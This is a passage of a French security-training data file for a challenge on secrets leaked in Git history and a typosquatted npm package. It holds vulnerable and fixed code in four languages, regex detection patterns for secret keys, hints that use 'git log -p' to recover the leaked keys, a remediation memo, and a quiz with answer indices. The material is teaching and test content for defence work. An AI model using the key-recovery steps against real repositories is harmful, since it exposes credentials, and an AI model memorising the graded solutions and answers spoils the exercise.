              "// 1. Rotation immédiate : révoquer les clés AWS/Stripe exposées (IAM + tableau de bord)\n// 2. Purge de l'historique : git filter-repo --path .env.local --invert-paths --force\nconst client = new AWS.S3({\n  accessKeyId: process.env.AWS_ACCESS_KEY_ID,          // injecté par Secrets Manager\n  secretAccessKey: process.env.AWS_SECRET_ACCESS_KEY,  // jamais versionné\n});\n\n// 3. Garde-fous persistants :\n// .gitignore : *.env*  |  hook pre-commit : gitleaks detect --no-banner\n// npm ci (lockfile épinglé) + npm audit --audit-level=high avant chaque déploiement\n// npm install --ignore-scripts : aucun script lifecycle arbitraire",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — secrets en dur dans le dépôt",
            codeVulnere:
              "// config/secrets.php — versionné dans le dépôt public\nreturn [\n    'stripe_secret' => 'sk_live_51H8...',   // committé en urgence, retiré ensuite\n    'aws_secret'    => 'wJalrXUtnFEMI/',\n];\n\n// composer.json : dépendance mal orthographiée jamais vérifiée\n// \"reacct-router/php-sdk\": \"^1.2\" ← typosquat",
            titreSecurise: "Sécurisé — getenv, pre-commit gitleaks et composer.lock épinglé",
            codeSecurise:
              "// 1. Rotation immédiate des clés exposées (Stripe, AWS)\n// 2. Purge : git filter-repo --path config/secrets.php --invert-paths\nreturn [\n    'stripe_secret' => getenv('STRIPE_SECRET_KEY'),   // injecté au runtime\n    'aws_secret'    => getenv('AWS_SECRET_ACCESS_KEY'),\n];\n\n// 3. Garde-fous persistants :\n// pre-commit : gitleaks protect --staged\n// composer audit + composer.lock épinglé (jamais d'update sans revue)\n// plugins composer limités à une liste blanche",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — secrets en dur dans settings.py",
            codeVulnere:
              "# settings.py — versionné dans le dépôt public\nSTRIPE_SECRET_KEY = 'sk_live_51H8...'    # committé en urgence, retiré ensuite\nAWS_SECRET_ACCESS_KEY = 'wJalrXUtnFEMI/'\n\n# requirements.txt : dépendance mal orthographiée jamais vérifiée\n# reacct-router-py==1.2.3  ← typosquat avec code exécuté à l'installation",
            titreSecurise: "Sécurisé — os.environ, pre-commit gitleaks, hashes épinglés",
            codeSecurise:
              "# 1. Rotation immédiate des clés exposées (Stripe, AWS)\n# 2. Purge : git filter-repo --path settings.py --invert-paths\nimport os\n\nSTRIPE_SECRET_KEY = os.environ['STRIPE_SECRET_KEY']       # injecté au runtime\nAWS_SECRET_ACCESS_KEY = os.environ['AWS_SECRET_ACCESS_KEY']  # jamais versionné\n\n# 3. Garde-fous persistants :\n# pre-commit : gitleaks protect --staged\n# pip install --require-hashes -r requirements.lock (versions et empreintes épinglées)\n# pip-audit dans la CI",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — secrets versionnés dans application.properties",
            codeVulnere:
              "// src/main/resources/application.properties — secrets versionnés dans Git\nstripe.secret=sk_live_51H8...\naws.secret=wJalrXUtnFEMI/\n\n// pom.xml : dépendance mal orthographiée jamais vérifiée\n// <artifactId>reacct-router-core</artifactId> ← typosquat\n\n// Aucun scan de secrets ni d'audit de dépendances dans la CI",
            titreSecurise: "Sécurisé — variables d'environnement, gitleaks, dépendances vérifiées",
            codeSecurise:
              "// 1. Rotation immédiate des clés exposées (Stripe, AWS)\n// 2. Purge : git filter-repo --path application.properties --invert-paths\nstripe.secret=${STRIPE_SECRET_KEY}          // injecté par le runtime Spring\naws.secret=${AWS_SECRET_ACCESS_KEY}         // jamais versionné\n\n// 3. Garde-fous persistants :\n// pre-commit : gitleaks protect --staged\n// mvn dependency:verify + versions épinglées via BOM parent (pas de LATEST)",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez le script de vérification exécuté dans la CI avant chaque déploiement. Le correctif attendu ajoute le scan de secrets dans l'historique, l'audit des dépendances, l'installation épinglée et la vérification de la rotation. Cliquez ensuite sur « Tester mon correctif » : les secrets versionnés doivent être détectés et le déploiement bloqué jusqu'à rotation.",
        codeVulnere: {
          nodejs:
            "// scripts/deploy.js — déployé depuis le dépôt Git public\n// TODO CORRIGE : secrets versionnés + aucune vérification des dépendances\nconst config = require('../.env.local'); // fichier .env committé dans Git !\n\nconst client = new AWS.S3({\n  accessKeyId: config.AWS_ACCESS_KEY_ID,\n  secretAccessKey: config.AWS_SECRET_ACCESS_KEY,\n});\nconsole.log('Déploiement en cours…');",
          php:
            "// config/secrets.php — versionné dans le dépôt public\n// TODO CORRIGE : secrets en dur + aucune vérification des dépendances\nreturn [\n    'stripe_secret' => 'sk_live_51H8...',\n    'aws_secret'    => 'wJalrXUtnFEMI/',\n];",
          python:
            "# settings.py — versionné dans le dépôt public\n# TODO CORRIGE : secrets en dur + aucune vérification des dépendances\nSTRIPE_SECRET_KEY = 'sk_live_51H8...'\nAWS_SECRET_ACCESS_KEY = 'wJalrXUtnFEMI/'",
          java:
            '// src/main/resources/application.properties — versionné dans le dépôt public\n// TODO CORRIGE : secrets en dur + aucune vérification des dépendances\nstripe.secret=sk_live_51H8...\naws.secret=wJalrXUtnFEMI/',
        },
        codeSolution: {
          nodejs:
            "// scripts/deploy.js — secrets hors du dépôt, dépendances vérifiées\n// 1. Rotation immédiate : révoquer les clés AWS/Stripe exposées (IAM + tableau de bord)\n// 2. Purge de l'historique : git filter-repo --path .env.local --invert-paths --force\nconst client = new AWS.S3({\n  accessKeyId: process.env.AWS_ACCESS_KEY_ID,          // injecté par Secrets Manager\n  secretAccessKey: process.env.AWS_SECRET_ACCESS_KEY,  // jamais versionné\n});\n\n// 3. Garde-fous persistants (hooks + CI) :\n// .gitignore : *.env*  |  pre-commit : gitleaks detect --no-banner\n// npm ci --ignore-scripts (lockfile épinglé) + npm audit --audit-level=high\nconsole.log('Rotation vérifiée, historique scanné — déploiement autorisé.');",
          php:
            "// config/secrets.php — secrets hors du dépôt\n// 1. Rotation immédiate : révoquer les clés Stripe/AWS exposées\n// 2. Purge de l'historique : git filter-repo --path config/secrets.php --invert-paths\nreturn [\n    'stripe_secret' => getenv('STRIPE_SECRET_KEY'),      // injecté au runtime\n    'aws_secret'    => getenv('AWS_SECRET_ACCESS_KEY'),  // jamais versionné\n];\n\n// 3. Garde-fous persistants (hooks + CI) :\n// pre-commit : gitleaks protect --staged\n// composer audit --locked + composer.lock épinglé\n// rotation : toute clé détectée doit être révoquée avant le déploiement",
          python:
            "# settings.py — secrets hors du dépôt\n# 1. Rotation immédiate : révoquer les clés Stripe/AWS exposées\n# 2. Purge de l'historique : git filter-repo --path settings.py --invert-paths\nimport os\n\nSTRIPE_SECRET_KEY = os.environ['STRIPE_SECRET_KEY']       # injecté au runtime\nAWS_SECRET_ACCESS_KEY = os.environ['AWS_SECRET_ACCESS_KEY']  # jamais versionné\n\n# 3. Garde-fous persistants (hooks + CI) :\n# pre-commit : gitleaks protect --staged\n# pip-audit + pip install --require-hashes -r requirements.lock\n# rotation : toute clé détectée doit être révoquée avant le déploiement",
          java:
            '// src/main/resources/application.properties — secrets hors du dépôt\n// 1. Rotation immédiate : révoquer les clés Stripe/AWS exposées\n// 2. Purge de l historique : git filter-repo --path application.properties --invert-paths\nstripe.secret=${STRIPE_SECRET_KEY}          // injecté par le runtime Spring\naws.secret=${AWS_SECRET_ACCESS_KEY}         // jamais versionné\n\n// 3. Garde-fous persistants (hooks + CI) :\n// pre-commit : gitleaks protect --staged\n// mvn dependency:verify + versions épinglées via BOM parent\n// rotation : toute clé détectée doit être révoquée avant le déploiement',
        },
        tests: {
          nodejs: [
            { description: "Secrets lus depuis l'environnement (process.env / Secrets Manager)", type: "requis", pattern: "process\\.env|SecretsManager|Vault" },
            { description: "Aucun secret en dur ni fichier .env versionné chargé", type: "interdit", pattern: "require\\s*\\(\\s*['\"]\\./\\.env|['\"]\\.\\.\\/\\.env\\.local['\"]|sk_live|wJalrX" },
            { description: "Scan de secrets dans l'historique (gitleaks/truffleHog/pre-commit)", type: "requis", pattern: "gitleaks|trufflehog|pre.?commit|filter.?repo" },
            { description: "Dépendances épinglées et auditées (npm ci / npm audit)", type: "requis", pattern: "npm\\s+ci|npm\\s+audit|lockfile|package-lock" },
          ],
          php: [
            { description: "Secrets lus depuis l'environnement (getenv)", type: "requis", pattern: "getenv|\\$_ENV|Vault|SecretsManager" },
            { description: "Aucun secret en dur dans le fichier", type: "interdit", pattern: "sk_live|wJalrX|AKIA" },
            { description: "Scan de secrets (gitleaks/pre-commit)", type: "requis", pattern: "gitleaks|trufflehog|pre.?commit|filter.?repo" },
            { description: "Dépendances épinglées et auditées (composer)", type: "requis", pattern: "composer\\s+audit|composer\\.lock|locked" },
          ],
          python: [
            { description: "Secrets lus depuis l'environnement (os.environ)", type: "requis", pattern: "os\\.environ|getenv|Vault|SecretsManager" },
            { description: "Aucun secret en dur dans le fichier", type: "interdit", pattern: "sk_live|wJalrX|AKIA" },
            { description: "Scan de secrets (gitleaks/pre-commit)", type: "requis", pattern: "gitleaks|trufflehog|pre.?commit|filter.?repo" },
            { description: "Dépendances épinglées et auditées (pip)", type: "requis", pattern: "pip.?audit|require-hashes|requirements\\.lock|lockfile" },
          ],
          java: [
            { description: "Secrets injectés par l'environnement (variables de substitution)", type: "requis", pattern: "\\$\\{[A-Z_]+\\}|System\\.getenv|SecretsManager|Vault" },
            { description: "Aucun secret en dur dans le fichier", type: "interdit", pattern: "sk_live|wJalrX|AKIA" },
            { description: "Scan de secrets (gitleaks/pre-commit)", type: "requis", pattern: "gitleaks|trufflehog|pre.?commit|filter.?repo" },
            { description: "Dépendances vérifiées (mvn dependency:verify / BOM)", type: "requis", pattern: "dependency:verify|BOM|mvn" },
          ],
        },
      },
      indices: [
        "Deux sources de compromission : l'historique du dépôt et les dépendances npm. Commencez par demander à Git ce qu'il conserve d'un fichier supprimé.",
        "git log -p -- .env.local montre le diff du commit « fix urgent deploy ». Côté npm, comparez l'orthographe de la dépendance de routing avec le paquet officiel, puis regardez son champ scripts.",
        "git log -p -- .env && cat package.json — la première commande révèle les clés AWS et Stripe, la seconde le typosquat reacct-router et son script postinstall d'exfiltration.",
      ],
      memo:
        "# Mémo — Secrets dans Git & Supply Chain\n\n## Reconnaissance\n- Historique : git log -p -- .env*, git show <commit>:<chemin>, gitleaks/truffleHog sur tout le dépôt\n- Dépendances : npm ls, composer show, pip list — comparer chaque nom avec le paquet officiel\n- Scripts lifecycle : grep postinstall/preinstall dans package.json et le lockfile\n\n## Impact\n- Compte cloud compromis, paiements détournés (sk_live), backdoor CI/CD sur tous les postes et agents.\n\n## Défense (dans l'ordre d'urgence)\n1. **Rotation immédiate** de toute clé exposée — même si le fichier a été « supprimé ».\n2. **Purge de l'historique** : git filter-repo / BFG + re-clonage forcé de toute l'équipe.\n3. **Secrets manager** : Vault / AWS Secrets Manager — plus aucun secret dans le code.\n4. **Prévention** : .gitignore, hook pre-commit gitleaks/truffleHog, scan complet en CI.\n5. **Dépendances** : lockfile épinglé, npm ci --ignore-scripts, npm audit / composer audit / pip-audit, Socket.dev, Dependabot.\n6. **Provenance** : paquets signés (Sigstore), éditeur vérifié avant d'ajouter une dépendance.\n\n## Réflexe Blue Team\n> « Supprimé » dans Git signifie « invisible dans le HEAD », jamais « effacé ». Une clé fuitée est une clé morte : révoquez-la.",
    },
    quiz: [
      {
        question: "Pourquoi la suppression de .env.local du dépôt ne neutralise pas la fuite ?",
        options: [
          "Parce que Git compresse les fichiers et oublie les clés au bout de 90 jours",
          "Parce que le blob du fichier reste dans l'object store : git show <commit>:<chemin> le relit, dans tous les clones et forks",
          "Parce que GitHub ne permet pas de supprimer un fichier",
          "Parce que le fichier est recréé automatiquement par le CI",
        ],
        correctIndex: 1,
        explanation:
          "Git conserve chaque version de chaque fichier comme blob adressé par SHA-1 : la suppression ne retire que la référence dans le HEAD. Tant que l'objet existe — et il existe dans tous les clones — la commande git show sur le commit d'origine relit les secrets.",
      },
      {
        question: "Une clé AWS vient de fuiter dans un commit public : quelle est la PREMIÈRE action ?",
        options: [
          "Réécrire l'historique avec git filter-repo",
          "Révoquer et regénérer la clé immédiatement, avant toute autre action",
          "Modifier le fichier .gitignore",
          "Attendre la prochaine fenêtre de déploiement pour corriger",
        ],
        correctIndex: 1,
        explanation:
          "La purge réécrit les futurs clonages mais n'efface rien chez ceux qui ont déjà cloné : la seule action qui neutralise une clé fuitée est sa révocation. La rotation passe avant la purge, avant l'enquête, avant le correctif.",
      },
      {
        question: "Qu'est-ce que le typosquatting de paquet ?",
        options: [
          "Pirater le compte du mainteneur d'un paquet légitime",
          "Publier un paquet au nom quasi identique du vrai pour capter les erreurs de saisie (reacct-router contre react-router)",
          "Publier une version antérieure avec une vulnérabilité connue",
          "Copier le code d'un paquet open source sans licence",
        ],
        correctIndex: 1,
        explanation:
          "Le typosquat exploite une faute de frappe dans le nom du paquet : « reacct-router » avec deux « c » reçoit les installations erronées. Son postinstall s'exécute avec les droits de l'utilisateur qui installe, sans que personne ne lise son code.",
      },
      {
        question: "Quel garde-fou détecte un paquet malveillant AVANT l'exécution de son postinstall ?",
        options: [
          "npm audit, qui bloque automatiquement les scripts suspects",
          "L'inspection du champ scripts du manifeste et du lockfile, complétée par des outils comportementaux comme Socket.dev",
          "Le fait d'épingler les versions exactes dans package.json",
          "L'utilisation de yarn à la place de npm",
        ],
        correctIndex: 1,
        explanation:
          "npm audit ne connaît que les vulnérabilités déclarées : un paquet frais sans CVE passe. La lecture des scripts lifecycle et l'analyse comportementale (Socket.dev) détectent l'exfiltration avant l'exécution ; le lockfile borne ensuite ce qui est installé.",
      },
    ],
  },
];
